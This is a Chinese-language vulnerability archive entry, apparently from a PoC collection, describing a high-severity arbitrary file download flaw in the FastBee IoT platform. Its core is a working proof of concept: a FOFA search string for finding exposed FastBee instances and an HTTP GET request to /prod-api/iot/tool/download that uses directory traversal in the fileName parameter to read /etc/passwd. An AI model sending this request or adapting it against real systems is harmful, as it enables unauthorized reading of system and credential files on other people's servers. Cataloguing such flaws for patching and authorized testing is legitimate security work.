---
title: 蜂信物联(FastBee)物联网平台download存在任意文件下载漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: 蜂信物联FastBee
published: '2024-09-02'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8117.html
biupoc_url: https://poc.biu.life/ti/4EJdE29afOMu3peQUxvd3woqJMqva0KlCIPjGzFndelbcB4iFxGuKKrm6ZFApOpmzVB29V5EupS81qFZDlREX41W0nA-A6rEMzEuBBVQsQ_Dhw65v0lmZoho5guKb7eRk0Rp
references: []
---

# 蜂信物联(FastBee)物联网平台download存在任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4EJdE29afOMu3peQUxvd3woqJMqva0KlCIPjGzFndelbcB4iFxGuKKrm6ZFApOpmzVB29V5EupS81qFZDlREX41W0nA-A6rEMzEuBBVQsQ_Dhw65v0lmZoho5guKb7eRk0Rp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：蜂信物联FastBee
- **收录日期**：2024-09-02
- **PoC 状态**：Public

## 描述

FastBee是一款简单易用的开源物联网平台，适合中小企业和个人学习使用。适用于智能家居、智慧办公、智慧社区、农业监测、水利监测、工业控制等。蜂信物联(FastBee)物联网平台download存在任意文件下载漏洞，可能导致敏感信息泄露、数据盗窃及其他安全风险，从而对系统和用户造成严重危害。

## PoC

```http
# 蜂信物联(FastBee)物联网平台download存在任意文件下载漏洞



蜂信物联(FastBee)物联网平台download存在任意文件下载漏洞，可能导致敏感信息泄露、数据盗窃及其他安全风险，从而对系统和用户造成严重危害。



## fofa



```javascript

"fastbee"

```



## poc



```javascript

GET /prod-api/iot/tool/download?fileName=/../../../../../../../../../etc/passwd HTTP/1.1

Host:

Accept-Encoding: gzip, deflate, br

```
```

独立文件：[`pocs/2024/2024_蜂信物联-fastbee-物联网平台download存在任意文件下载漏洞.http`](../../pocs/2024/2024_蜂信物联-fastbee-物联网平台download存在任意文件下载漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8117.html
- 无
